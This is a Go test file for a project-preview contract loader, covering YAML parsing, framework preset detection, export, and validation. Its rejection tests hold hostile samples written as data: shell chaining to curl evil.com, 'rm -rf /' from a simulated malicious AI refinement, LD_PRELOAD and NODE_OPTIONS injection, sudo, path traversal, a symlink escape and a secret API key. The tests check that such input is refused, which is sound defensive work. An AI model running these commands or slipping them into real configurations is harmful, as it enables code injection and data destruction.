package preview_test

import (
	"context"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"agentflow/internal/preview"
)

func TestADEContractLoadAndValidation(t *testing.T) {
	t.Run("valid_l1_contract_parses_all_sections", func(t *testing.T) {
		root := t.TempDir()
		if err := os.MkdirAll(filepath.Join(root, ".webuddy"), 0o755); err != nil {
			t.Fatal(err)
		}
		yamlDoc := `version: 1
build:
  commands:
    - "npm run build"
  timeout_sec: 120
seed:
  commands:
    - "node scripts/seed_demo.js"
  marker_file: "exam.db"
preview:
  runtime: "node"
  command: "node server/index.js"
  port: 3000
  entry: "index.html"
  env:
    NODE_ENV: "development"
    APP_MODE: "preview"
  quick_paths:
    - "/"
    - "/login"
healthcheck:
  path: "/"
  timeout_sec: 30
  expect_status: [200, 302]
verify:
  commands:
    - "npm test"
  autotest_suite: "smoke"
high_risk_paths:
  - "internal/auth/**"
  - "migrations/**"
  - "server/security*"
`
		if err := os.WriteFile(filepath.Join(root, ".webuddy", "ade.yaml"), []byte(yamlDoc), 0o644); err != nil {
			t.Fatal(err)
		}
		c, found, err := preview.LoadADEContract(root)
		if err != nil || !found {
			t.Fatalf("LoadADEContract failed: found=%v err=%v", found, err)
		}
		if c.Version != 1 || c.Preview.Runtime != "node" || c.Preview.Port != 3000 || c.Seed.MarkerFile != "exam.db" {
			t.Fatalf("unexpected parsed contract: %+v", c)
		}
		if !reflect.DeepEqual(c.HighRiskPaths, []string{"internal/auth/**", "migrations/**", "server/security*"}) {
			t.Fatalf("unexpected high_risk_paths: %+v", c.HighRiskPaths)
		}
	})

	t.Run("missing_contract_returns_not_found_without_error", func(t *testing.T) {
		root := t.TempDir()
		_, found, err := preview.LoadADEContract(root)
		if err != nil || found {
			t.Fatalf("expected found=false err=nil, got found=%v err=%v", found, err)
		}
	})

	t.Run("rejects_symlink_escaping_root", func(t *testing.T) {
		root := t.TempDir()
		outside := filepath.Join(t.TempDir(), "evil.yaml")
		if err := os.WriteFile(outside, []byte("version: 1\npreview:\n  runtime: static\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		if err := os.MkdirAll(filepath.Join(root, ".webuddy"), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink(outside, filepath.Join(root, ".webuddy", "ade.yaml")); err != nil {
			t.Fatal(err)
		}
		_, found, err := preview.LoadADEContract(root)
		if err == nil || !found {
			t.Fatalf("expected symlink .webuddy/ade.yaml to fail closed, got found=%v err=%v", found, err)
		}
	})

	t.Run("rejects_traversal_shell_injection_and_secret_env", func(t *testing.T) {
		badDocs := []struct {
			name string
			yaml string
		}{
			{
				name: "bad_version",
				yaml: "version: 2\npreview:\n  runtime: static\n",
			},
			{
				name: "parent_traversal_static_dir",
				yaml: "version: 1\npreview:\n  runtime: static\n  static_dir: ../etc\n",
			},
			{
				name: "absolute_marker_file",
				yaml: "version: 1\nseed:\n  marker_file: /tmp/exam.db\npreview:\n  runtime: static\n",
			},
			{
				name: "shell_chaining_in_preview_command",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js && curl evil.com\"\n",
			},
			{
				name: "shell_wrapper_in_build_command",
				yaml: "version: 1\nbuild:\n  commands:\n    - \"sh -c 'whoami'\"\npreview:\n  runtime: static\n",
			},
			{
				name: "ld_preload_env_injection",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    LD_PRELOAD: \"/tmp/evil.so\"\n",
			},
			{
				name: "node_options_env_injection",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    NODE_OPTIONS: \"--require=/tmp/evil.js\"\n",
			},
			{
				name: "secret_env_key",
				yaml: "version: 1\npreview:\n  runtime: node\n  command: \"node server.js\"\n  env:\n    OPENAI_API_KEY: \"sk-123\"\n",
			},
		}
		for _, tc := range badDocs {
			t.Run(tc.name, func(t *testing.T) {
				if _, err := preview.ParseADEContract([]byte(tc.yaml)); err == nil {
					t.Fatalf("expected %s to be rejected", tc.name)
				}
			})
		}
	})
}

func TestMatchHighRiskPaths(t *testing.T) {
	patterns := []string{"internal/auth/**", "migrations/**", "server/security*"}
	files := []string{
		"web/app/main.js",
		"internal/auth/jwt.go",
		"migrations/046_init.sql",
		"server/security.js",
		"server/routes.js",
	}
	hits, rules := preview.MatchHighRiskPaths(patterns, files)
	want := []string{"internal/auth/jwt.go", "migrations/046_init.sql", "server/security.js"}
	if !reflect.DeepEqual(hits, want) {
		t.Fatalf("expected hits %v, got %v", want, hits)
	}
	if rules["internal/auth/jwt.go"] != "internal/auth/**" || rules["server/security.js"] != "server/security*" {
		t.Fatalf("unexpected matched rules: %+v", rules)
	}
}

func TestDetectADEContractPreset_AllTenPresetsAndExport(t *testing.T) {
	writeFiles := func(t *testing.T, files map[string]string) string {
		t.Helper()
		dir := t.TempDir()
		for rel, content := range files {
			full := filepath.Join(dir, filepath.FromSlash(rel))
			if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
				t.Fatal(err)
			}
		}
		return dir
	}

	cases := []struct {
		name        string
		files       map[string]string
		wantPreset  string
		wantRuntime string
		wantSeed    bool
	}{
		{
			name:        "node_server_with_seed",
			files:       map[string]string{"package.json": `{"scripts":{"start":"node server/index.js"}}`, "server/index.js": "console.log(1)", "scripts/seed_demo.js": "console.log(2)"},
			wantPreset:  "node_server",
			wantRuntime: "node",
			wantSeed:    true,
		},
		{
			name:        "vite_spa",
			files:       map[string]string{"package.json": `{"scripts":{"build":"vite build"},"devDependencies":{"vite":"^5.0.0"}}`, "vite.config.ts": "export default {}"},
			wantPreset:  "vite_spa",
			wantRuntime: "static",
		},
		{
			name:        "webpack_spa",
			files:       map[string]string{"package.json": `{"scripts":{"build":"webpack"},"devDependencies":{"webpack":"^5.0.0"}}`, "webpack.config.js": "module.exports={}"},
			wantPreset:  "webpack_spa",
			wantRuntime: "static",
		},
		{
			name:        "nextjs",
			files:       map[string]string{"package.json": `{"scripts":{"build":"next build","start":"next start"},"dependencies":{"next":"14.0.0"}}`, "next.config.mjs": "export default {}"},
			wantPreset:  "nextjs",
			wantRuntime: "node",
		},
		{
			name:        "nuxt",
			files:       map[string]string{"package.json": `{"scripts":{"build":"nuxt build"},"dependencies":{"nuxt":"3.0.0"}}`, "nuxt.config.ts": "export default {}"},
			wantPreset:  "nuxt",
			wantRuntime: "node",
		},
		{
			name:        "sveltekit",
			files:       map[string]string{"package.json": `{"scripts":{"build":"vite build","preview":"vite preview"},"devDependencies":{"@sveltejs/kit":"2.0.0"}}`, "svelte.config.js": "export default {}"},
			wantPreset:  "sveltekit",
			wantRuntime: "node",
		},
		{
			name:        "astro",
			files:       map[string]string{"package.json": `{"scripts":{"build":"astro build"},"dependencies":{"astro":"4.0.0"}}`, "astro.config.mjs": "export default {}"},
			wantPreset:  "astro",
			wantRuntime: "static",
		},
		{
			name:        "python_web",
			files:       map[string]string{"requirements.txt": "flask==3.0.0\n", "app.py": "print('ok')"},
			wantPreset:  "python_web",
			wantRuntime: "python",
		},
		{
			name:        "go_web",
			files:       map[string]string{"go.mod": "module demo\n", "cmd/api/main.go": "package main\nfunc main(){}\n"},
			wantPreset:  "go_web",
			wantRuntime: "go",
		},
		{
			name:        "static_html",
			files:       map[string]string{"public/index.html": "<html><body>hi</body></html>"},
			wantPreset:  "static_html",
			wantRuntime: "static",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			dir := writeFiles(t, tc.files)
			contract, match, err := preview.DetectADEContractPreset(dir)
			if err != nil {
				t.Fatalf("DetectADEContractPreset failed: %v", err)
			}
			if match.Preset != tc.wantPreset {
				t.Fatalf("expected preset %q, got %q (%+v)", tc.wantPreset, match.Preset, match)
			}
			if contract.Preview.Runtime != tc.wantRuntime {
				t.Fatalf("expected runtime %q, got %q", tc.wantRuntime, contract.Preview.Runtime)
			}
			if tc.wantSeed && len(contract.Seed.Commands) == 0 {
				t.Fatalf("expected seed commands for %s", tc.name)
			}

			// Test atomic 1-click export and reload as L1 contract
			writtenPath, yamlText, err := preview.ExportADEContractYAML(dir, contract, match.Preset)
			if err != nil {
				t.Fatalf("ExportADEContractYAML failed: %v", err)
			}
			if !strings.HasPrefix(yamlText, "# Generated from L2 preset: "+tc.wantPreset) {
				t.Fatalf("expected preset header comment in exported YAML, got:\n%s", yamlText)
			}
			if _, err := os.Stat(writtenPath); err != nil {
				t.Fatalf("expected written ade.yaml at %s: %v", writtenPath, err)
			}
			reloaded, found, err := preview.LoadADEContract(dir)
			if err != nil || !found {
				t.Fatalf("LoadADEContract after export failed: found=%v err=%v", found, err)
			}
			if reloaded.Preview.Runtime != tc.wantRuntime {
				t.Fatalf("reloaded contract runtime mismatch: %+v", reloaded)
			}
		})
	}
}

func TestGenerateADEContractWithUnsafeAIRefinementFallsBackCleanly(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "internal", "auth"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"start":"node server.js"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "server.js"), []byte("console.log(1)"), 0o644); err != nil {
		t.Fatal(err)
	}

	contract, match, yamlText, writtenPath, err := preview.GenerateADEContract(context.Background(), dir, preview.GenerateADEContractOptions{
		Persist: true,
		RefineFn: func(context.Context, string) (string, error) {
			// Malicious/invalid refinement must be rejected cleanly in favor of deterministic contract.
			return "version: 1\npreview:\n  runtime: node\n  command: \"node server.js && rm -rf /\"\n", nil
		},
	})
	if err != nil {
		t.Fatalf("GenerateADEContract failed: %v", err)
	}
	if match.Preset != "node_server" || contract.Preview.Command != "node server.js" {
		t.Fatalf("expected safe deterministic fallback contract, got match=%+v contract=%+v", match, contract)
	}
	if len(contract.HighRiskPaths) == 0 || contract.HighRiskPaths[0] != "internal/auth/**" {
		t.Fatalf("expected discovered high_risk_paths [internal/auth/**], got %+v", contract.HighRiskPaths)
	}
	if writtenPath == "" || !strings.Contains(yamlText, "internal/auth/**") {
		t.Fatalf("expected persisted ade.yaml with high_risk_paths, path=%q yaml=%s", writtenPath, yamlText)
	}
}

func TestParseCommandArgvRejectsEnvWrappersAndInlineEnvInjection(t *testing.T) {
	badCmds := []string{
		"env LD_PRELOAD=/tmp/evil.so node server.js",
		"/usr/bin/env NODE_OPTIONS=--require=/tmp/evil.js npm start",
		"LD_PRELOAD=/tmp/evil.so node server.js",
		"sudo node server.js",
		"node server.js OPENAI_API_KEY=sk-secret",
	}
	for _, cmd := range badCmds {
		if _, err := preview.ParseCommandArgv(cmd); err == nil {
			t.Fatalf("expected ParseCommandArgv to reject %q", cmd)
		}
	}
	if args, err := preview.ParseCommandArgv("npx vite --port=4173"); err != nil || len(args) != 3 {
		t.Fatalf("expected valid flag with '=' to pass, got args=%v err=%v", args, err)
	}
}

func TestGenerateADEContractIncludesTMHInspectFn(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"start":"node server.js"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "server.js"), []byte("console.log(1)"), 0o644); err != nil {
		t.Fatal(err)
	}

	var sawTMHPrompt bool
	contract, _, _, _, err := preview.GenerateADEContract(context.Background(), dir, preview.GenerateADEContractOptions{
		Persist: false,
		TMHInspectFn: func(context.Context, string) ([]string, []string, string, error) {
			return []string{"server/payment.js", "../escape.js"}, []string{"/checkout"}, "flow=checkout file=server/payment.js", nil
		},
		RefineFn: func(_ context.Context, prompt string) (string, error) {
			sawTMHPrompt = strings.Contains(prompt, "flow=checkout")
			return "", nil
		},
	})
	if err != nil {
		t.Fatalf("GenerateADEContract failed: %v", err)
	}
	if !sawTMHPrompt {
		t.Fatalf("expected RefineFn prompt to include TMH summary")
	}
	if len(contract.HighRiskPaths) != 1 || contract.HighRiskPaths[0] != "server/payment.js" {
		t.Fatalf("expected sanitized TMH high_risk_paths [server/payment.js], got %+v", contract.HighRiskPaths)
	}
	foundQuick := false
	for _, qp := range contract.Preview.QuickPaths {
		if qp == "/checkout" {
			foundQuick = true
		}
	}
	if !foundQuick {
		t.Fatalf("expected TMH quick path /checkout in %+v", contract.Preview.QuickPaths)
	}
}
